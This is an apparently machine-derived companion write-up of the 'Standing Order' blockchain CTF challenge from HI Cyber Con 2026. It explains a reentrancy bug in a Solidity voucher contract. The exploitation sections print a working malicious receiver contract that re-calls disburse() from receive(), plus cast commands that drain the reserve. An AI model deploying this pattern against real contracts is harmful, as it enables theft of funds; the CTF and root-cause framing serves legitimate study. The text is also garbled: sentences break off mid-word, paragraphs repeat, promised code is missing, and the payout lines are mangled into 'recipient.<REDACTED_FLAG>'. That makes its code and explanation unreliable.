# Standing Order — HI Cyber Con 2026

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-38FE130BDF87B9F9`
> Repository: ushoxa/HI-Cyber-Con-2026-CTF
> Original path: Blockchain/Standing Order/Standing Order.md
> Source: https://github.com/ushoxa/HI-Cyber-Con-2026-CTF/blob/5a244e972dd80965ae1d786de3661c334351a04e/Blockchain/Standing%20Order/Standing%20Order.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** HI Cyber Con 2026 CTF
**Difficulty:** 

## Description

The challenge presents a grant program that distributes ETH through committee-approved vouchers. Two functions are responsible for processing payments: acknowledge() — handles onboarding credits. disburse() — handles committee-approved payments. Both functions verify vouchers using the same cryptographic signature verification mechanism. Our objective is to drain the program's reserve until less than 1% of its original balance remains. The provided files contain the Solidity source code for Setup.sol and Disbursement.sol.

## Concept

After examining Setup.sol, we discover the following parameters: The contract initially holds 20 ETH, but we only have a committee-signed voucher authorizing a 1 ETH payment. The win condition is implemented as: Therefore, we need to reduce the contract's balance below 0.2 ETH.

## Objective

Reproduce the documented solution for Standing Order — HI Cyber Con 2026 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. Initial Analysis
- 2. Initial Analysis (command 2)
- 3. Vulnerability Discovery
- 3. Vulnerability Discovery (command 2)

## Tools

python

## Phases

### analysis: 2. Initial Analysis

After examining Setup.sol, we discover the following parameters: The contract initially holds 20 ETH, but we only have a committee-signed voucher authorizing a 1 ETH payment. The win condition is implemented as: Therefore, we need to reduce the contract's balance below 0.2 ETH.

Documented artifact:
uint256 public constant RESERVE = 20 ether;
uint256 public constant VOUCHER_AMOUNT = 1 ether;
uint256 public constant VOUCHER_NONCE = 0;

### analysis: 2. Initial Analysis (command 2)

After examining Setup.sol, we discover the following parameters: The contract initially holds 20 ETH, but we only have a committee-signed voucher authorizing a 1 ETH payment. The win condition is implemented as: Therefore, we need to reduce the contract's balance below 0.2 ETH.

Documented artifact:
function isSolved() external view returns (bool) {
    return address(disbursement).balance < (RESERVE / 100);
}

### recon: 3. Vulnerability Discovery

The vulnerability becomes clear when comparing the two redemption functions. The acknowledge() function follows the checks-effects-interactions pattern: Here, the voucher is marked as used before the ETH transfer. However, disburse() performs these operations in the opposite order: This introduces a classic reentrancy vulnerability. When disburse() sends ETH to a smart contract, the recipient's receive() function executes before voucherUsed[digest] is updated. The recipient can therefore call di

Documented artifact:
voucherUsed[digest] = true;

(bool ok,) = recipient.<REDACTED_FLAG>("");
require(ok, "pay: failed");

### recon: 3. Vulnerability Discovery (command 2)

The vulnerability becomes clear when comparing the two redemption functions. The acknowledge() function follows the checks-effects-interactions pattern: Here, the voucher is marked as used before the ETH transfer. However, disburse() performs these operations in the opposite order: This introduces a classic reentrancy vulnerability. When disburse() sends ETH to a smart contract, the recipient's receive() function executes before voucherUsed[digest] is updated. The recipient can therefore call di

Documented artifact:
(bool ok,) = recipient.<REDACTED_FLAG>("");
require(ok, "pay: failed");

voucherUsed[digest] = true;

### recon: 3. Vulnerability Discovery (command 3)

The vulnerability becomes clear when comparing the two redemption functions. The acknowledge() function follows the checks-effects-interactions pattern: Here, the voucher is marked as used before the ETH transfer. However, disburse() performs these operations in the opposite order: This introduces a classic reentrancy vulnerability. When disburse() sends ETH to a smart contract, the recipient's receive() function executes before voucherUsed[digest] is updated. The recipient can therefore call di

Documented artifact:
return keccak256(abi.encodePacked(amount, nonce));

### exploitation: 4. Exploitation

We deploy a malicious receiver contract that repeatedly calls disburse() whenever it receives ETH. Our exploit uses the following logic: The attack proceeds as follows: 1. Read the valid committee voucher from the Setup contract. 2. Deploy our malicious receiver contract. 3. Invoke attack() using the legitimate 1 ETH voucher. 4. The vulnerable contract transfers 1 ETH to our receiver. 5. Our receive() function immediately calls disburse() again. 6. Because the original execution has not yet upda

Documented artifact:
function attack(
    uint256 amount,
    uint256 nonce,
    bytes calldata sig
) external {
    voucherAmount = amount;
    voucherNonce = nonce;
    voucherSignature = sig;

    target.disburse(
        address(this),
        amount,
        nonce,
        sig
    );
}

receive() external payable {
    if (address(target).balance >= voucherAmount) {
        target.disburse(
            address(this),
            voucherAmount,
            voucherNonce,
            voucherSignature
        );
    }
}

### exploitation: 5. Running the Exploit

We automated the exploitation using Python and Foundry (forge and cast). The solver retrieves the instance configuration from /info, reads the voucher directly from the Setup contract, deploys the malicious receiver, and executes the attack. The relevant transaction is sent using Foundry: The attack reenters 20 times, transferring 1 ETH per call and emptying the 20 ETH reserve. After the exploit, we verify the challenge condition: The contract returns: The challenge instance then allows retrieva

```bash
python3 solve.py
```

**Expected:** true

### exploitation: 5. Running the Exploit (command 2)

We automated the exploitation using Python and Foundry (forge and cast). The solver retrieves the instance configuration from /info, reads the voucher directly from the Setup contract, deploys the malicious receiver, and executes the attack. The relevant transaction is sent using Foundry: The attack reenters 20 times, transferring 1 ETH per call and emptying the 20 ETH reserve. After the exploit, we verify the challenge condition: The contract returns: The challenge instance then allows retrieva

```bash
cast send "$EXPLOIT" \
  "attack(uint256,uint256,bytes)" \
  "$AMOUNT" "$NONCE" "$SIGNATURE" \
  --rpc-url "$RPC_URL" \
  --private-key "$PRIVATE_KEY" \
  --gas-limit 5000000
```

**Expected:** true

### exploitation: 5. Running the Exploit (command 3)

We automated the exploitation using Python and Foundry (forge and cast). The solver retrieves the instance configuration from /info, reads the voucher directly from the Setup contract, deploys the malicious receiver, and executes the attack. The relevant transaction is sent using Foundry: The attack reenters 20 times, transferring 1 ETH per call and emptying the 20 ETH reserve. After the exploit, we verify the challenge condition: The contract returns: The challenge instance then allows retrieva

```bash
cast call "$SETUP" \
  "isSolved()(bool)" \
  --rpc-url "$RPC_URL"
```

**Expected:** true

### analysis: 6. Root Cause

The vulnerability is caused by violating the checks-effects-interactions pattern. The vulnerable function performs an external interaction before updating its internal state. Consequently, an attacker-controlled contract can recursively redeem the same authorization before the contract records its consumption. A secure implementation should update the voucher state before transferring ETH: A reentrancy guard can provide additional protection.

Documented artifact:
voucherUsed[digest] = true;

(bool ok,) = recipient.<REDACTED_FLAG>("");
require(ok, "pay: failed");

## Source

- Repository: `ushoxa/HI-Cyber-Con-2026-CTF`
- Path: `Blockchain/Standing Order/Standing Order.md`
- Commit: `5a244e972dd80965ae1d786de3661c334351a04e`
- URL: https://github.com/ushoxa/HI-Cyber-Con-2026-CTF/blob/5a244e972dd80965ae1d786de3661c334351a04e/Blockchain/Standing%20Order/Standing%20Order.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
